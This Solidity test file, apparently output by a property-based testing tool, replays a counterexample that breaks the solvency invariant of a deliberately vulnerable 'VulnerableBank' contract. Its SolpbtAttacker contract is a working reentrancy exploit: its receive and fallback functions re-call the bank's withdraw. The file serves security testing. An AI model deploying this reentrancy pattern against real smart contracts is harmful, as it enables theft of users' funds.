// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.27;

import "../BankSolvency.sol";

interface SolpbtVm {
    function prank(address) external;
    function deal(address, uint256) external;
    function etch(address, bytes calldata) external;
    function warp(uint256) external;
    function roll(uint256) external;
    function prevrandao(bytes32) external;
}

contract SolpbtAttacker {
    VulnerableBank private immutable target;
    uint256 private armed;
    uint256 private armedValue;

    constructor(VulnerableBank t0) {
        target = t0;
    }

    receive() external payable {
        reenter();
    }

    fallback() external payable {
        reenter();
    }

    function call_deposit() public payable {
        target.deposit{value: msg.value}();
    }

    function arm_deposit(uint256 value) public {
        armed = 1;
        armedValue = value;
    }

    function call_withdraw() public {
        target.withdraw();
    }

    function arm_withdraw() public {
        armed = 2;
    }

    function reenter() private {
        uint256 k = armed;
        if (k == 0) {
            return;
        }
        armed = 0;
        if (k == 1) {
            target.deposit{value: armedValue}();
        } else {
            if (k == 2) {
                target.withdraw();
            }
        }
    }
}

/// Contraexemplo encontrado pelo solpbt (semente 1, sequência 102): invariante quebrado: BankSolvencyTest.invariant_solvent().
contract BankReentrancyCounterexample {
    SolpbtVm private constant vm = SolpbtVm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address private constant solvencyTest = address(uint160(0xc0000002));
    address private constant attacker = address(uint160(0xc0000001));
    address private constant bank = address(uint160(0xc0000000));
    address private constant ator1 = address(uint160(0x10000));
    address private constant ator2 = address(uint160(0x20000));
    address private constant ator3 = address(uint160(0x30000));

    error SolpbtStepDiffers(uint256 step, bool ok, bytes ret);

    function setUp() public {
        vm.warp(1);
        vm.roll(1);
        vm.prevrandao(bytes32(uint256(0)));
        vm.deal(ator1, 1000000);
        vm.deal(ator2, 1000000);
        vm.deal(ator3, 1000000);
        // VulnerableBank()
        _deploy(ator1, bank, type(VulnerableBank).creationCode, 0);
        // SolpbtAttacker(bank)
        _deploy(ator1, attacker, bytes.concat(type(SolpbtAttacker).creationCode, hex"00000000000000000000000000000000000000000000000000000000c0000000"), 0);
        // BankSolvencyTest(bank)
        _deploy(ator1, solvencyTest, bytes.concat(type(BankSolvencyTest).creationCode, hex"00000000000000000000000000000000000000000000000000000000c0000000"), 0);
    }

    function test_counterexample() public {
        bool ok;
        bytes memory ret;
        // 1. ator1 → VulnerableBank(bank).deposit{value: 1}()  ⇒ ok
        vm.prank(ator1);
        (ok, ret) = bank.call{value: 1}(abi.encodeCall(VulnerableBank.deposit, ()));
        _check(1, ok, ret, true, "");
        // 2. ator1 → SolpbtAttacker(attacker).call_deposit{value: 1}()  ⇒ ok
        vm.prank(ator1);
        (ok, ret) = attacker.call{value: 1}(abi.encodeCall(SolpbtAttacker.call_deposit, ()));
        _check(2, ok, ret, true, "");
        // 3. ator1 → SolpbtAttacker(attacker).arm_withdraw()  ⇒ ok
        vm.prank(ator1);
        (ok, ret) = attacker.call(abi.encodeCall(SolpbtAttacker.arm_withdraw, ()));
        _check(3, ok, ret, true, "");
        // 4. ator1 → SolpbtAttacker(attacker).call_withdraw()  ⇒ ok
        vm.prank(ator1);
        (ok, ret) = attacker.call(abi.encodeCall(SolpbtAttacker.call_withdraw, ()));
        _check(4, ok, ret, true, "");
        (ok, ret) = address(this).call(abi.encodeCall(this.solpbtCheck, ()));
        require(ok && abi.decode(ret, (bool)), "solpbt: invariante quebrado: BankSolvencyTest.invariant_solvent()");
    }

    /// A propriedade violada no fim do contraexemplo (um revert também a viola).
    function solpbtCheck() external returns (bool) {
        vm.prank(ator1);
        return BankSolvencyTest(payable(solvencyTest)).invariant_solvent();
    }

    function _deploy(address from, address where, bytes memory init, uint256 value) private {
        vm.etch(where, init);
        vm.prank(from);
        (bool ok, bytes memory runtime) = where.call{value: value}("");
        require(ok, "solpbt: falha na implanta\u00e7\u00e3o");
        vm.etch(where, runtime);
    }

    function _check(uint256 step, bool ok, bytes memory ret, bool wantOk, bytes memory want) private pure {
        if (ok != wantOk || keccak256(ret) != keccak256(want)) revert SolpbtStepDiffers(step, ok, ret);
    }
}
